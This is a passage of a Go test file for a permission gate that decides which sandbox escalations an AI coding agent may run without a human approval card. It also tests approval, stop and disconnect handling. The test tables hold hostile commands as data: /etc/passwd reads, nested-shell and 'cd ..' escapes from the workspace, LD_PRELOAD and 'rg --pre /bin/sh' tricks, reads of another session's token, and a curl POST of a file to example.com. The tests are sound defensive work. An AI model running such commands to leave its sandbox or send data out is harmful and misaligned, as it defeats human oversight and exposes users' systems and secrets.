		if !dshSubwordsStayInRoots(scheme+"://example.com/a/b", "/srv/work", []string{"/srv/work"}) {
			t.Errorf("rejected network scheme %q", scheme)
		}
	}
}

func TestDshWorkspaceConfinement(t *testing.T) {
	t.Setenv("ORBIT_HOME", "/orbit-runner-home")
	for command, want := range workspaceConfinementCases {
		ask := dshPermissionAsk{Name: "bash", Input: map[string]interface{}{
			"command": command, "sandbox_permissions": "danger-full-access", "justification": "probe",
		}}
		if got := dshEscalatedCommandRoutine(ask, "/srv/work"); got != want {
			t.Errorf("routine(%q) = %v, want %v", command, got, want)
		}
	}
}

// TestDshAutoRoutineEscalation: which escalations Auto may allow without a person. The commands are
// shaped like the ones dsh task sessions escalated in an isolated worktree (2026-10-07/08).
func TestDshAutoRoutineEscalation(t *testing.T) {
	// A runner home outside every temp area, so a path beside the cache root is judged as the
	// runner's own state and not as /tmp (the check is pure string work; nothing is created).
	t.Setenv("ORBIT_HOME", "/orbit-runner-home")
	cacheRoot := runnerCacheRoot()
	escalation := func(command, workdir string) dshPermissionAsk {
		input := map[string]interface{}{"command": command, "description": "probe", "sandbox_permissions": "danger-full-access", "justification": "probe"}
		if workdir != "" {
			input["workdir"] = workdir
		}
		return dshPermissionAsk{Name: "bash", Input: input}
	}
	for _, tc := range []struct {
		name, command, workdir string
		want                   bool
	}{
		{name: "comment quote before a separate command", command: "echo ok # '\ncp ./sample /outside-workspace/report.txt # '"},
		{name: "comment after a delimiter", command: "echo ok;# '\necho next", want: true},
		{name: "literal mid-word hash", command: "echo foo#bar", want: true},
		{name: "literal hash in git ref", command: "git show HEAD#1", want: true},
		{name: "quoted hash", command: "echo '# literal'", want: true},
		{name: "grep bare color with external path", command: "grep --color 'root' '/outside-workspace/report.txt'"},
		{name: "grep bare colour with external path", command: "grep --colour 'root' '/outside-workspace/report.txt'"},
		{name: "grep bare color with workspace path", command: "grep --color 'root' src/main.go", want: true},
		{name: "grep explicit color with workspace path", command: "grep --color=auto 'root' src/main.go", want: true},
		{name: "ripgrep separate color value", command: "rg --color never 'foo' src/", want: true},
		{name: "ripgrep depth and thread values", command: "rg --max-depth 2 --threads 1 -j 1 '/pattern' src/", want: true},
		{name: "GNU grep does not consume a depth value", command: "grep --max-depth 2 '/outside-workspace/report.txt'"},
		{name: "GNU grep does not consume a thread value", command: "grep --threads 1 '/outside-workspace/report.txt'"},
		{name: "GNU grep does not consume a short thread value", command: "grep -j 1 '/outside-workspace/report.txt'"},
		{name: "ANSI-C quoting in a mixed word", command: "cat .$'\\x2e\\x2fsample.txt'"},
		{name: "ANSI-C quoted path", command: "cat $'/outside-workspace/report.txt'"},
		{name: "locale quoted path", command: "cat $\"src/main.go\""},
		{name: "literal ANSI-C opener in double quotes", command: "echo \"literal $' text\"", want: true},
		{name: "literal locale opener in single quotes", command: "echo 'literal $\" text'", want: true},
		{name: "absolute brace branch", command: "cp {./a,/etc/evil}"},
		{name: "empty brace branch", command: "cat {,/etc/passwd}"},
		{name: "absolute first branch", command: "cat {/etc/passwd,a}"},
		{name: "relative first branch", command: "cat {../secret,a}"},
		{name: "absolute brace prefix", command: "cat /etc/{passwd,shadow}"},
		{name: "relative brace prefix", command: "cat a/../../{secret,x}"},
		{name: "parent assembled with suffix", command: "cat {.,..}/secret"},
		{name: "nested brace list", command: "cat src/{a,{b,../../escape}}"},
		{name: "brace range", command: "cat src/{1..3}"},
		{name: "quoted format", command: `git log --format='{"h":"%h"}'`, want: true},
		{name: "quoted repetition", command: "rg -n 'foo{1,3}'", want: true},
		{name: "commit", command: "git add -A && git commit -q -m 'session work'", want: true},
		{name: "commit in the workspace by absolute cd", command: "cd /w && git add -A && git commit -q -F - <<'EOF'\nfix(api): GET /admin/sign-in answers ~/.secret no more\n\nSee /root/orbit/.git/worktrees/x.\nEOF", want: true},
		{name: "message from command substitution", command: "git commit -q -m \"$(cat <<'MSG'\nfeat: one\nMSG\n)\" && git log --oneline -1", want: true},
		{name: "merge with workdir", command: "git merge origin/main --no-edit 2>&1 | tail -30; echo \"EXIT=${PIPESTATUS[0]}\"", workdir: "/w", want: true},
		{name: "amend", command: "git add -A && git commit -q --amend --no-edit && git status --short | head -3", want: true},
		{name: "build cache", command: "cd src/runner-go && go test -count=1 ./...", want: true},
		{name: "the shared cache root", command: "GOCACHE=" + cacheRoot + "/go-build go test ./...", want: true},
		{name: "runner state outside the shared cache root", command: "cp out " + filepath.Dir(cacheRoot) + "/config.json", want: false},
		{name: "message file in tmp", command: "git commit -F /tmp/msg.txt > /dev/null", want: true},
		{name: "index file named by PWD", command: "GIT_INDEX_FILE=$PWD/.probe-index git read-tree HEAD", want: true},
		{name: "prose in a quoted message", command: "git add a.ts && git commit -q -m \"docs: the Gmail / Google Workspace limit, see ~/notes and ../x\n\nSpotted in \\\"5.2\\\".\" && git status --short", want: true},
		{name: "message that runs a command", command: "git commit -q -m \"$(cp out ~/.bashrc)\"", want: false},
		{name: "message flag of another program", command: "git commit -am x && install -m '/etc/x' out", want: false},
		{name: "push", command: "git push origin HEAD:refs/heads/probe", want: false},
		{name: "fetch", command: "git fetch origin main && git merge origin/main", want: false},
		{name: "install", command: "npm install && npm test", want: false},
		{name: "inline interpreter", command: "python3 -c 'import os' && git commit -am x", want: false},
		{name: "interpreter reads a here-document", command: "python3 - <<'PY'\nprint(1)\nPY", want: false},
		{name: "unterminated here-document", command: "git commit -F - <<'EOF'\nmessage", want: false},
		{name: "write into HOME", command: "git commit -am x && echo y >> ~/.bashrc", want: false},
		{name: "HOME variable", command: "git commit -am x && cp out \"$HOME/out\"", want: false},
		{name: "unknown variable path", command: "cat \"$D/secret\" > leak && git add leak", want: false},
		{name: "absolute path elsewhere", command: "git commit -am x && cp build/out /etc/motd", want: false},
		{name: "cd elsewhere", command: "cd /root/orbit && git commit -am x", want: false},
		{name: "dot-dot leaves", command: "cd .. && git commit -am x", want: false},
		{name: "bare cd", command: "cd && git status", want: false},
		{name: "git -C elsewhere", command: "git -C /root/orbit commit -am x", want: false},
		{name: "recursive delete", command: "rm -rf build && go test ./...", want: false},
		{name: "workdir elsewhere", command: "git status", workdir: "/etc", want: false},
		{name: "cluster change", command: "kubectl apply -f deploy.yaml", want: false},
		{name: "container", command: "docker compose up -d", want: false},

		// Positive cases: safe in-workspace subshells, local git/grep/echo patterns, and catalogued Orbit CLI.
		{name: "subshell vitest web", command: "(cd src/web && npx vitest run src/components/App.test.tsx)", want: true},
		{name: "subshell npm test shared", command: "(cd src/shared && npm test)", want: true},
		{name: "subshell abs workspace cd", command: "(cd /w/src/web && npx vitest run src/App.test.tsx)", want: true},
		{name: "subshell cd back to workspace root", command: "(cd src/web && cd .. && ls)", want: true},
		{name: "subshell relative sibling read inside workspace", command: "(cd src/web && cat ../shared/types.ts)", want: true},
		{name: "chained in-workspace subshells", command: "(cd src/web && npx vitest run src/App.test.tsx) && (cd src/shared && npm test)", want: true},
		{name: "git show refspec", command: "git show origin/main:src/runner-go/dsh_permissions.go", want: true},
		{name: "git log oneline", command: "git log --oneline -n 5", want: true},
		{name: "git diff -C", command: "git diff -C", want: true},
		{name: "git show --stat -C", command: "git show --stat -C", want: true},
		{name: "git rev-parse --git-dir", command: "git rev-parse --git-dir", want: true},
		{name: "multiline git add and second -m route text", command: "git add src/a.ts \\\n  src/b.ts && git commit -m \"subject\" -m \"Read GET /api/runner/release and GET /runners/:id\"", want: true},
		{name: "echo section header and git grep regex piped to grep -v", command: "echo \"=== 1. Web / macOS / Android ===\"\ngit grep -n -C 12 \"<LandingLink\\|/landings\" origin/main -- src/web/src/ | grep -v \"\\.test\\.\"", want: true},
		{name: "orbit cli task list", command: "'/orbit-runner-home/bin/orbit' task list --json", want: true},
		{name: "orbit cli task create-batch tmp", command: "'/orbit-runner-home/bin/orbit' task create-batch --tasks \"$(cat /tmp/tasks.json)\" --receipt", want: true},

		// Negative cases: subshell/cd/loop/wrapper/shell escapes, dangerous verbs, env overrides, outside paths, grep exec flags.
		{name: "subshell cd /etc", command: "(cd /etc && cat passwd)", want: false},
		{name: "subshell cd ../..", command: "(cd ../.. && ls)", want: false},
		{name: "subshell cd .. from root", command: "(cd .. && ls)", want: false},
		{name: "subshell cd src/web then ../../..", command: "(cd src/web && cd ../../.. && ls)", want: false},
		{name: "subshell cd src then ../..", command: "(cd src && cd ../.. && ls)", want: false},
		{name: "subshell relative sibling read outside workspace", command: "(cd src/web && cat ../../../secret)", want: false},
		{name: "subshell cd src/web then outer cat ../secret", command: "(cd src/web && cd ..) && cat ../secret", want: false},
		{name: "sequential double dot-dot escape from nested workdir", command: "cd .. && cd .. && ls", workdir: "/w/src", want: false},
		{name: "env and builtin wrapper cd escape", command: "FOO=1 builtin cd .. && cd .. && ls", workdir: "/w/src", want: false},
		{name: "command -p wrapper cd escape", command: "command -p cd .. && cd .. && ls", workdir: "/w/src", want: false},
		{name: "exec -a wrapper nested bash cd escape", command: "exec -a sh bash -c 'cd .. && cd .. && ls'", workdir: "/w/src", want: false},
		{name: "bash -ec nested shell cd escape", command: "bash -ec 'cd .. && cd .. && ls'", workdir: "/w/src", want: false},
		{name: "env bash -c cd escape", command: "env bash -c 'cd .. && cd .. && ls'", workdir: "/w/src", want: false},
		{name: "env -C outside cd", command: "env -C .. ls", workdir: "/w/src", want: false},
		{name: "timeout bash -ec cd escape", command: "timeout 10 bash -ec 'cd .. && cd .. && ls'", workdir: "/w/src", want: false},
		{name: "piped script to bash", command: "echo 'cd .. && cd .. && ls' | bash", workdir: "/w/src", want: false},
		{name: "subshell piped script to bash", command: "(echo 'cd .. && cd .. && ls') | bash", workdir: "/w/src", want: false},
		{name: "here-string to bash", command: "bash <<< 'cd .. && cd .. && ls'", workdir: "/w/src", want: false},
		{name: "for loop relative cd escape", command: "for i in 1 2 3; do cd ..; done", workdir: "/w/src", want: false},
		{name: "for loop PWD dot-dot escape", command: "for i in 1 2 3; do cd \"$PWD/..\"; done", workdir: "/w/src", want: false},
		{name: "short-circuit untaken cd before semicolon dot-dot", command: "false && cd src/web; cd ..", want: false},
		{name: "short-circuit untaken cd before || dot-dot", command: "false && cd src/web && (true) || cd ..", want: false},
		{name: "failing cd before semicolon dot-dot", command: "cd nonexistent; cd ..", want: false},
		{name: "cd dot-dot then attached git -C../..", command: "cd .. && git -C../.. status", workdir: "/w/src/web", want: false},
		{name: "subshell git push", command: "(cd src/web && git push)", want: false},
		{name: "subshell git fetch", command: "(cd src/web && git fetch origin)", want: false},
		{name: "subshell git pull", command: "(cd src/web && git pull)", want: false},
		{name: "subshell git reset --hard", command: "(cd src/web && git reset --hard HEAD)", want: false},
		{name: "subshell git clean", command: "(cd src/web && git clean -fd)", want: false},
		{name: "subshell git worktree add", command: "(cd src/web && git worktree add ../wt)", want: false},
		{name: "subshell docker build", command: "(cd src/web && docker build .)", want: false},
		{name: "subshell podman run", command: "(cd src/web && podman run alpine true)", want: false},
		{name: "subshell remote curl", command: "(cd src/web && curl https://example.com)", want: false},
		{name: "subshell ssh", command: "(cd src/web && ssh host ls)", want: false},
		{name: "subshell sudo", command: "(cd src/web && sudo ls)", want: false},
		{name: "subshell python3 -c", command: "(cd src/web && python3 -c 'import os')", want: false},
		{name: "subshell node -e", command: "(cd src/web && node -e 'console.log(1)')", want: false},
		{name: "LD_PRELOAD override", command: "LD_PRELOAD=./evil.so ls", want: false},
		{name: "subshell LD_PRELOAD override", command: "(cd src/web && LD_PRELOAD=./evil.so npm test)", want: false},
		{name: "BASH_ENV override", command: "BASH_ENV=./hook.sh bash -c true", want: false},
		{name: "write outside unquoted", command: "echo x > /etc/motd", want: false},
		{name: "write outside quoted", command: "echo \"x\" > \"/etc/motd\"", want: false},
		{name: "cp outside to var tmp", command: "cp a /var/tmp/out", want: false},
		{name: "read other session tilde bg token", command: "cat ~/.orbit/runs/other-session/bg.token", want: false},
		{name: "read other session orbit home meta", command: "cat /orbit-runner-home/runs/other-session/meta.json", want: false},
		{name: "escaped slash outside read", command: "cat \\/etc/passwd", want: false},
		{name: "escaped dot-dot outside read", command: "cat \\.\\.\\/\\.\\.\\/etc/passwd", want: false},
		{name: "escaped slash cd /etc", command: "cd \\/etc && cat passwd", want: false},
		{name: "piped xargs outside read", command: "echo '/etc/passwd' | xargs cat", want: false},
		{name: "subshell piped xargs outside read", command: "(echo '/etc/passwd') | xargs cat", want: false},
		{name: "command subst outside read", command: "cat $(echo '/etc/passwd')", want: false},
		{name: "grep outside file", command: "grep \"root\" /etc/passwd", want: false},
		{name: "grep -f outside pattern file", command: "grep -f /etc/passwd src/a.go", want: false},
		{name: "rg --pre /bin/sh", command: "rg --pre /bin/sh \"x\" src/", want: false},
		{name: "rg --pre ./evil.sh", command: "rg --pre ./evil.sh \"x\" src/", want: false},
		{name: "rg -nr outside file", command: "rg -nr /etc/passwd src/", want: false},
		{name: "git grep -O pager command", command: "git grep -O /bin/sh \"x\"", want: false},
		{name: "orbit cli mcp excluded", command: "'/orbit-runner-home/bin/orbit' mcp", want: false},
		{name: "orbit cli secret exec excluded", command: "'/orbit-runner-home/bin/orbit' secret exec KEY -- env", want: false},
		{name: "orbit cli register excluded", command: "'/orbit-runner-home/bin/orbit' register", want: false},
		{name: "cp overwriting orbit cli", command: "cp evil '/orbit-runner-home/bin/orbit'", want: false},
		{name: "rm orbit cli", command: "rm '/orbit-runner-home/bin/orbit'", want: false},
		{name: "orbit cli reading outside /etc/passwd", command: "'/orbit-runner-home/bin/orbit' task create-batch --tasks \"$(cat /etc/passwd)\"", want: false},
		{name: "unmatched quote", command: "echo \"unterminated", want: false},
		{name: "unmatched paren", command: "(cd src/web && ls", want: false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := dshEscalatedCommandRoutine(escalation(tc.command, tc.workdir), "/w"); got != tc.want {
				t.Fatalf("routine(%q) = %v, want %v", tc.command, got, tc.want)
			}
		})
	}
	if dshEscalatedCommandRoutine(escalation("git commit -am x", ""), "") {
		t.Fatal("without a workspace nothing is routine")
	}
	t.Run("session-scoped extraRoots isolation", func(t *testing.T) {
		uploads := "/orbit-runner-home/runs/own-session/uploads"
		scratch := "/orbit-runner-home/runs/own-session/antigravity/antigravity-cli/brain/conv/scratch"
		for _, tc := range []struct {
			name    string
			command string
			want    bool
		}{
			{
				name:    "read/write inside session uploads",
				command: "cp out.txt " + uploads + "/report.txt && cat " + uploads + "/report.txt",
				want:    true,
			},
			{
				name:    "orbit cli reading task batch from session scratch",
				command: `'/orbit-runner-home/bin/orbit' task create-batch --tasks "$(cat ` + scratch + `/tasks.json)" --receipt`,
				want:    true,
			},
			{
				name:    "sibling bg.token in own session dir stays carded",
				command: "cat /orbit-runner-home/runs/own-session/bg.token",
				want:    false,
			},
			{
				name:    "other session uploads stays carded",
				command: "cat /orbit-runner-home/runs/other-session/uploads/x",
				want:    false,
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				if got := dshEscalatedCommandRoutine(escalation(tc.command, ""), "/w", uploads, scratch); got != tc.want {
					t.Fatalf("routine(%q, extraRoots) = %v, want %v", tc.command, got, tc.want)
				}
			})
		}
		if dshEscalatedCommandRoutine(escalation("cat "+scratch+"/tasks.json", ""), "/w") {
			t.Fatal("session scratch dir must remain carded without explicit extraRoots")
		}
	})
}

// TestDshWritableRoots: a workspace-write session's writable set is its workspace, the platform
// temp areas dsh's own sandbox profile grants, and the runner-owned shared cache root its Go and
// npm caches live in — the same root Codex's sandbox policy grants.
func TestDshWritableRoots(t *testing.T) {
	home := t.TempDir()
	t.Setenv("ORBIT_HOME", home)
	roots := dshWritableRoots("/work")
	want := []string{"/work", "/tmp", os.TempDir(), filepath.Join(home, "caches")}
	if runtime.GOOS == "windows" {
		// No /tmp there: it would name \tmp on the current drive.
		want = []string{"/work", os.TempDir(), filepath.Join(home, "caches")}
	}
	if !reflect.DeepEqual(roots, want) {
		t.Fatalf("dshWritableRoots() = %#v, want %#v", roots, want)
	}
}

// TestDshPermissionCard: the card Orbit files names the tool, its arguments and its call id, and
// only ALLOWED allows; an unreadable card is no decision.
func TestDshPermissionCard(t *testing.T) {
	var mu sync.Mutex
	var bodies []map[string]interface{}
	status := "ALLOWED"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method == "POST" {
			var body map[string]interface{}
			_ = json.NewDecoder(r.Body).Decode(&body)
			mu.Lock()
			bodies = append(bodies, body)
			mu.Unlock()
			_, _ = w.Write([]byte(`{"id":"card-1","status":"PENDING"}`))
			return
		}
		if status == "GONE" {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write([]byte(`{"id":"card-1","status":"` + status + `"}`))
	}))
	defer srv.Close()
	transport := NewTransport(srv.URL, "synthetic")
	ask := dshPermissionAsk{TurnID: "t1", ToolCallID: "call-1", Name: "bash", Input: map[string]interface{}{"command": "printf x > f"}}
	for want, decided := range map[string]string{"ALLOWED": dshAllowOnce, "DENIED": dshRejectOnce, "GONE": ""} {
		status = want
		if got := bridgeDshPermission(context.Background(), transport, "p4-session", ask); got != decided {
			t.Fatalf("%s -> %q, want %q", want, got, decided)
		}
	}
	if len(bodies) != 3 || bodies[0]["toolName"] != "bash" || bodies[0]["toolUseId"] != "call-1" || mapValue(bodies[0]["input"])["command"] != "printf x > f" {
		t.Fatalf("card bodies = %+v", bodies)
	}
}

func dshEscalatedWrite(path, content, mode string) dshPlan {
	return dshPlan{tool: "write", args: map[string]interface{}{"file_path": path, "content": content,
		"sandbox_permissions": mode, "justification": "P4 synthetic escalation"}}
}

func dshFileState(path string) string {
	data, err := os.ReadFile(path)
	if err != nil {
		return "absent"
	}
	return string(data)
}

// TestDshRealApprovalAllowOnce: in Default each escalation reaches a card showing the call dsh
// named only by id; an Allow lets that one operation through, and the next one asks again.
func TestDshRealApprovalAllowOnce(t *testing.T) {
	h := newDshRealHarness(t, "default", true)
	file, command := filepath.Join(h.work, "allowed.txt"), filepath.Join(h.work, "command.txt")
	h.model.plans = []dshPlan{
		dshEscalatedWrite(file, "P4 allowed write", "workspace-write"),
		{tool: "bash", args: map[string]interface{}{"command": "printf 'P4 allowed command' > command.txt", "description": "write via a command",
			"sandbox_permissions": "workspace-write", "justification": "P4 synthetic escalation"}},
		{text: "P4 allowed answer"},
	}
	h.start()
	h.send("t1", "message", "Write the file, then run the command.")
	card := h.waitCard(1)
	if card.Body["toolName"] != "write" || mapValue(card.Body["input"])["file_path"] != file || card.Body["toolUseId"] == "" {
		t.Fatalf("first card = %+v", card.Body)
	}
	if dshFileState(file) != "absent" {
		t.Fatal("nothing may be written before the decision")
	}
	h.cp.decide(card.ID, "ALLOWED")
	second := h.waitCard(2)
	if second.Body["toolName"] != "bash" || !strings.Contains(firstString(mapValue(second.Body["input"]), "command"), "command.txt") {
		t.Fatalf("an allow is once: the command must ask again: %+v", second.Body)
	}
	if dshFileState(file) != "P4 allowed write" || dshFileState(command) != "absent" {
		t.Fatalf("after one allow: file=%q command=%q", dshFileState(file), dshFileState(command))
	}
	h.cp.decide(second.ID, "ALLOWED")
	done := h.settled("t1")
	if done.Status != stSucceeded || dshFileState(command) != "P4 allowed command" {
		t.Fatalf("turn = %+v command=%q", done, dshFileState(command))
	}
	_, write := h.toolResult("t1", "write")
	_, bash := h.toolResult("t1", "bash")
	if write["status"] != "completed" || bash["status"] != "completed" {
		t.Fatalf("results = %+v / %+v", write, bash)
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"file": dshFileState(file), "command": dshFileState(command), "cards": 2})
}

// TestDshRealApprovalReject: a plain write is stopped by the read-only sandbox without a card; the
// escalation asks, Deny leaves nothing behind and the turn continues to its answer.
func TestDshRealApprovalReject(t *testing.T) {
	h := newDshRealHarness(t, "default", true)
	plain, denied := filepath.Join(h.work, "plain.txt"), filepath.Join(h.work, "denied.txt")
	h.model.plans = []dshPlan{
		{tool: "write", args: map[string]interface{}{"file_path": plain, "content": "P4 plain"}},
		dshEscalatedWrite(denied, "P4 denied write", "workspace-write"),
		{text: "P4 denied answer"},
	}
	h.start()
	h.send("t1", "message", "Try both writes.")
	card := h.waitCard(1)
	if mapValue(card.Body["input"])["file_path"] != denied {
		t.Fatalf("only the escalation asks: %+v", card.Body)
	}
	h.cp.decide(card.ID, "DENIED")
	done := h.settled("t1")
	if done.Status != stSucceeded || dshFileState(plain) != "absent" || dshFileState(denied) != "absent" {
		t.Fatalf("turn = %+v plain=%q denied=%q", done, dshFileState(plain), dshFileState(denied))
	}
	uses, results := h.tools("t1")
	failed := 0
	for id := range uses {
		if results[id]["status"] == "failed" {
			failed++
		}
	}
	if len(uses) != 2 || failed != 2 || len(h.cp.cards()) != 1 {
		t.Fatalf("both writes must fail, one card: uses=%d failed=%d cards=%d", len(uses), failed, len(h.cp.cards()))
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"plain": dshFileState(plain), "denied": dshFileState(denied)})
}

// TestDshRealApprovalStop: Stop while the card is open interrupts the turn; the card's later Allow
// reaches nothing, the write never happens, and the next turn runs clean.
func TestDshRealApprovalStop(t *testing.T) {
	h := newDshRealHarness(t, "default", true)
	file := filepath.Join(h.work, "stopped.txt")
	h.model.plans = []dshPlan{dshEscalatedWrite(file, "P4 stopped write", "workspace-write"), {text: "P4 after stop"}}
	h.start()
	h.send("t1", "message", "Write the file.")
	card := h.waitCard(1)
	h.send("stop", "interrupt", "")
	done := h.settled("t1")
	if done.Status != stInterrupted {
		t.Fatalf("turn = %+v", done)
	}
	h.cp.decide(card.ID, "ALLOWED") // the person answers after the stop
	time.Sleep(time.Second)
	h.send("t2", "message", "Continue.")
	next := h.settled("t2")
	if next.Status != stSucceeded || dshFileState(file) != "absent" {
		t.Fatalf("next = %+v file=%q", next, dshFileState(file))
	}
	if late := h.cp.cards()[0]; late.LatePoll {
		t.Fatal("the stopped card was still being read after its turn settled")
	}
	_, result := h.toolResult("t1", "write")
	if result["status"] != "failed" {
		t.Fatalf("the stopped tool needs a failed terminal: %+v", result)
	}
	if uses, _ := h.tools("t2"); len(uses) != 0 {
		t.Fatalf("the stopped write reached the next turn: %+v", uses)
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"file": dshFileState(file), "lateDecision": "ALLOWED"})
}

// TestDshRealApprovalDisconnect: the dsh process dies while the card is open. The turn fails with
// its tool settled, the card stops being read, and a later Allow has no process to reach.
func TestDshRealApprovalDisconnect(t *testing.T) {
	h := newDshRealHarness(t, "default", true)
	file := filepath.Join(h.work, "disconnected.txt")
	h.model.plans = []dshPlan{dshEscalatedWrite(file, "P4 disconnected write", "workspace-write")}
	h.start()
	h.send("t1", "message", "Write the file.")
	card := h.waitCard(1)
	h.kill()
	done := h.settled("t1")
	if done.Status != stFailed {
		t.Fatalf("a lost connection is not success: %+v", done)
	}
	select {
	case <-h.done:
	case <-time.After(20 * time.Second):
		t.Fatal("the session loop must end with its process")
	}
	h.cp.decide(card.ID, "ALLOWED")
	time.Sleep(time.Second)
	if dshFileState(file) != "absent" || h.cp.cards()[0].LatePoll {
		t.Fatalf("file=%q latePoll=%v", dshFileState(file), h.cp.cards()[0].LatePoll)
	}
	_, result := h.toolResult("t1", "write")
	if result["status"] != "failed" || !strings.Contains(firstString(result, "content"), "side effects may have occurred") {
		t.Fatalf("the open tool needs a failed terminal: %+v", result)
	}
	h.evidence(t.Name(), map[string]interface{}{"file": dshFileState(file), "status": done.Status})
}

// TestDshRealDontAskRejectsUnasked: Don't Ask files no card; the escalation is rejected, nothing is
// written and the rejection is visible in the transcript.
func TestDshRealDontAskRejectsUnasked(t *testing.T) {
	h := newDshRealHarness(t, "dontAsk", true)
	file := filepath.Join(h.work, "dont-ask.txt")
	h.model.plans = []dshPlan{dshEscalatedWrite(file, "P4 dont ask", "workspace-write"), {text: "P4 dont ask answer"}}
	h.start()
	h.send("t1", "message", "Write the file.")
	done := h.settled("t1")
	if done.Status != stSucceeded || dshFileState(file) != "absent" || len(h.cp.cards()) != 0 {
		t.Fatalf("turn = %+v file=%q cards=%d", done, dshFileState(file), len(h.cp.cards()))
	}
	if notes := h.notes("permission_denied"); len(notes) != 1 || notes[0]["name"] != "write" {
		t.Fatalf("notes = %+v", notes)
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"file": dshFileState(file), "cards": 0})
}

// TestDshRealAutoWorkspaceBoundary: Auto writes and runs commands inside the workspace without a
// card; a write outside the workspace and the temp directories is denied unless a card allows it.
func TestDshRealAutoWorkspaceBoundary(t *testing.T) {
	h := newDshRealHarness(t, "auto", true)
	inside := filepath.Join(h.work, "inside.txt")
	outsideDir := filepath.Join(userHome(), ".orbit-dsh-p4-outside-never-created")
	outside := filepath.Join(outsideDir, "outside.txt")
	if _, err := os.Stat(outsideDir); err == nil {
		t.Fatalf("%s must not exist", outsideDir)
	}
	t.Cleanup(func() { _ = os.RemoveAll(outsideDir) })
	h.model.plans = []dshPlan{
		{tool: "write", args: map[string]interface{}{"file_path": inside, "content": "P4 auto inside"}},
		{tool: "bash", args: map[string]interface{}{"command": "printf 'P4 auto command' > auto-command.txt", "description": "write in the workspace"}},
		{tool: "write", args: map[string]interface{}{"file_path": outside, "content": "P4 outside"}},
		dshEscalatedWrite(outside, "P4 outside escalated", "danger-full-access"),
		{text: "P4 auto answer"},
	}
	h.start()
	h.send("t1", "message", "Write inside, then outside.")
	card := h.waitCard(1)
	if mapValue(card.Body["input"])["file_path"] != outside || dshFileState(inside) != "P4 auto inside" ||
		dshFileState(filepath.Join(h.work, "auto-command.txt")) != "P4 auto command" {
		t.Fatalf("card = %+v inside=%q", card.Body, dshFileState(inside))
	}
	h.cp.decide(card.ID, "DENIED")
	done := h.settled("t1")
	if done.Status != stSucceeded || dshFileState(outside) != "absent" || len(h.cp.cards()) != 1 {
		t.Fatalf("turn = %+v outside=%q cards=%d", done, dshFileState(outside), len(h.cp.cards()))
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"inside": dshFileState(inside), "outside": dshFileState(outside), "cards": 1})
}

// TestDshRealAutoRoutineEscalation: an isolated session works in a linked worktree whose index,
// objects and refs live in the main repository's .git, outside workspace-write. In Auto the
// model's escalated commit and its escalated push are both allowed without a card, as Claude Code's
// Auto runs them (2026-12-16); the remote is a bare repository beside it.
// The repository sits under HOME because /tmp is writable in workspace-write and would hide that.
func TestDshRealAutoRoutineEscalation(t *testing.T) {
	base, err := os.MkdirTemp(userHome(), ".orbit-dsh-p4-routine-")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(base) })
	repo, worktree, remote := filepath.Join(base, "repo"), filepath.Join(base, "worktree"), filepath.Join(base, "remote.git")
	for _, dir := range []string{repo, remote} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	mustGit(t, repo, "init", "-q", "-b", "main")
	mustGit(t, repo, "config", "user.email", "test@orbit")
	mustGit(t, repo, "config", "user.name", "Test")
	commitFile(t, repo, "base.txt", "base\n", "base")
	mustGit(t, remote, "init", "-q", "--bare")
	mustGit(t, repo, "remote", "add", "origin", remote)
	mustGit(t, repo, "worktree", "add", "-q", "-b", "orbit/session", worktree)

	h := newDshRealHarness(t, "auto", true)
	h.work = worktree
	commit := "printf 'session change\\n' > change.txt && git add change.txt && git commit -q -m 'session change' && git log --oneline -1"
	push := "git push origin HEAD:refs/heads/published"
	h.model.plans = []dshPlan{
		{tool: "bash", args: map[string]interface{}{"command": commit, "description": "commit the change"}},
		{tool: "bash", args: map[string]interface{}{"command": commit, "description": "commit the change",
			"sandbox_permissions": "danger-full-access", "justification": "the worktree's index lives in the main repository's .git"}},
		{tool: "bash", args: map[string]interface{}{"command": push, "description": "publish the branch",
			"sandbox_permissions": "danger-full-access", "justification": "publish the branch"}},
		{text: "P4 routine answer"},
	}
	h.start()
	h.send("t1", "message", "Commit the change, then publish it.")
	done := h.settled("t1")
	branch := mustGit(t, repo, "log", "--format=%s", "orbit/session")
	published, _ := git(remote, "rev-parse", "--verify", "-q", "refs/heads/published")
	if done.Status != stSucceeded || !strings.Contains(branch, "session change") || strings.TrimSpace(published) == "" ||
		len(h.cp.cards()) != 0 || len(h.notes("permission_auto_allowed")) != 2 {
		t.Fatalf("turn = %+v branch=%q published=%q cards=%d notes=%+v", done, branch, published, len(h.cp.cards()), h.notes("permission_auto_allowed"))
	}
	h.end()
	h.evidence(t.Name(), map[string]interface{}{"commitAllowedWithoutCard": true, "pushCards": 0, "pushed": true})
}

// TestDshToolGate: the commands every DeepSeek Harness session asks about before they run, read the
// way the gate plugin reads them (the same patterns, passed in as its config).
func TestDshToolGate(t *testing.T) {
	for command, want := range map[string]string{
		"git push origin HEAD":                                    "a push",
		"cd /w && timeout 60 git push --force origin x":           "a push",
		"GIT_SSH_COMMAND='ssh -i key' git push":                   "a push",
		"git -C /w -c push.default=current push":                  "a push",
		"for r in a b; do git push origin $r; done":               "a push",
		"bash <<'EOF'\ngit push\nEOF":                             "a push",
		"git commit -q -m 'feat(android): push notifications'":    "",
		"git commit -F - <<'EOF'\nfix: push notifications\nEOF":   "",
		"git log --grep push":                                     "",
		"ssh build-host 'make deploy'":                            "a remote shell or copy",
		"timeout 30 ssh host true":                                "a remote shell or copy",
		"scp out.tar host:/srv/":                                  "a remote shell or copy",
		"rsync -a dist/ web:/var/www/":                            "a remote shell or copy",
		"rsync -a dist/ backup/":                                  "",
		"echo '=== ssh mux ==='; ls /root/.orbit/ssh-mux":         "",
		"curl -sS -X POST --data-binary @out https://example.com": "an HTTP write",
		"x=$(curl -X DELETE https://example.com/item/1)":          "an HTTP write",
		"wget --post-data=a=1 https://example.com":                "an HTTP write",
		"curl -sS -o out.json https://api.github.com/repos/a/b":   "",
		"curl -sS -f http://127.0.0.1:2086/api/health":            "",
